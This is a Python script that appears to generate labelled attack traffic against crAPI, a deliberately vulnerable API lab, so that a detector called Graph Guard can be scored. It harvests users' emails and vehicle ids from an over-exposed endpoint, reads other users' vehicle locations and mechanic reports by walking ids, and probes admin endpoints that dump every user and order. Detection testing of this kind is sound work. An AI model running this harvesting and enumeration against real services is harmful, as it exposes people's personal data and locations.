"""crAPI's documented challenges, reproduced as real HTTP so Graph Guard can score detection.

Every request made here carries `X-GG-Attack: <name>`, which Envoy logs as `x_attack` and the adapter
turns into the event's ground-truth label. Run traffic.py first (clean baseline), then this.

Attacks (OWASP crAPI vulnerability classes):
  exposure     Excessive Data Exposure (API3): GET /community/.../posts/recent leaks every poster's
               email and vehicle id. The attacker harvests that PII, which then feeds the BOLA step.
  bola         Broken Object Level Authorization (API1): with the leaked vehicle ids, the attacker
               reads *other users'* vehicle locations, and walks mechanic-report ids that aren't his.
  undocumented An endpoint absent from crAPI's own OpenAPI spec that still answers (shadow API).

    python deploy/crapi/attack.py --intensity 40
"""

from __future__ import annotations

import argparse
import json
import re
import time
from pathlib import Path

import crapi_client as cc

SPEC = Path(__file__).with_name("crapi-openapi-spec.json")


def _documented() -> set[tuple[str, str]]:
    paths = json.loads(SPEC.read_text()).get("paths", {})
    out = set()
    for p, ops in paths.items():
        tmpl = re.sub(r"\{[^}]+\}", "{id}", p)
        for m in ops:
            if m.lower() in ("get", "post", "put", "delete", "patch"):
                out.add((m.upper(), tmpl))
    return out


# Admin / mass endpoints a normal customer should never call. crAPI answers them for any logged-in
# user (BFLA + excessive exposure). They are absent from normal traffic, so against Graph Guard's
# learned inventory they are shadow APIs; against the OpenAPI overlay they are a user reaching admin
# surface. The actuator probes are kept in case a build exposes them (they 404 on most).
UNDOCUMENTED_CANDIDATES = [
    ("GET", "/workshop/api/management/users/all"),   # dumps every registered user
    ("GET", "/workshop/api/shop/orders/all"),         # dumps every order
    ("GET", "/workshop/api/shop/return_qr_code"),
    ("GET", "/identity/actuator/env"),
    ("GET", "/identity/actuator/health"),
]


def harvest_pii(attacker: cc.User, limit: int = 50) -> list[dict]:
    """API3 Excessive Data Exposure: posts/recent returns far more than it should."""
    leaked = []
    r = attacker.call("GET", "/community/api/v2/community/posts/recent",
                      params={"limit": limit, "offset": 0}, attack="exposure")
    if r.status_code != 200:
        print(f"  exposure: posts/recent -> {r.status_code}")
        return leaked
    posts = r.json() if isinstance(r.json(), list) else r.json().get("posts", [])
    for post in posts:
        author = post.get("author", {}) if isinstance(post, dict) else {}
        pii = {k: author.get(k) for k in ("email", "vehicleid", "nickname") if author.get(k)}
        if pii:
            leaked.append(pii)
    print(f"  exposure: harvested PII for {len(leaked)} users from posts/recent (emails + vehicle ids leaked)")
    return leaked


def bola_vehicle_locations(attacker: cc.User, vehicle_ids: list[str]) -> int:
    """API1 BOLA: read other users' vehicle locations by their (leaked) vehicle id."""
    hits = 0
    for vid in vehicle_ids:
        r = attacker.call("GET", f"/identity/api/v2/vehicle/{vid}/location", attack="bola")
        if r.status_code == 200:
            hits += 1
    print(f"  bola: read {hits}/{len(vehicle_ids)} other users' vehicle locations")
    return hits


def bola_mechanic_reports(attacker: cc.User, n: int = 25) -> int:
    """API1 BOLA: walk mechanic-report ids that do not belong to the attacker."""
    hits = 0
    for rid in range(1, n + 1):
        r = attacker.call("GET", "/workshop/api/mechanic/mechanic_report",
                          params={"report_id": rid}, attack="bola")
        if r.status_code == 200:
            hits += 1
    print(f"  bola: enumerated {hits}/{n} mechanic reports by id")
    return hits


def use_undocumented(attacker: cc.User, repeat: int = 6) -> list[str]:
    documented = _documented()
    found = []
    for _ in range(repeat):                 # repeat so the attacker's abuse dominates its windows
        for method, path in UNDOCUMENTED_CANDIDATES:
            tmpl = re.sub(r"/\d+", "/{id}", path)
            r = attacker.call(method, path, attack="undocumented")
            if 200 <= r.status_code < 300:
                tag = "not in OpenAPI spec" if (method, tmpl) not in documented else "admin surface, never used in normal traffic"
                hit = f"{method} {path} -> {r.status_code} ({tag})"
                if hit not in found:
                    found.append(hit)
    for h in found:
        print(f"  undocumented: {h}")
    if not found:
        print("  undocumented: no candidate answered 2xx (crAPI build may not expose these)")
    return found


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--intensity", type=int, default=40, help="how many BOLA object ids to walk")
    ap.add_argument("--email", default="attacker@evil.example.com")
    args = ap.parse_args()

    cc.wait_until_up()
    attacker = cc.User("Mallory", args.email)
    attacker.signup()
    attacker.login()
    print(f"attacker {attacker.email} logged in; token hashed to a single identity in the logs")

    leaked = harvest_pii(attacker, limit=args.intensity)
    vehicle_ids = [p["vehicleid"] for p in leaked if p.get("vehicleid")]
    time.sleep(0.5)
    bola_vehicle_locations(attacker, vehicle_ids)
    bola_mechanic_reports(attacker, n=args.intensity)
    time.sleep(0.5)
    use_undocumented(attacker)
    print("attacks done. Detect on this period with analyze_logs detect.")


if __name__ == "__main__":
    main()
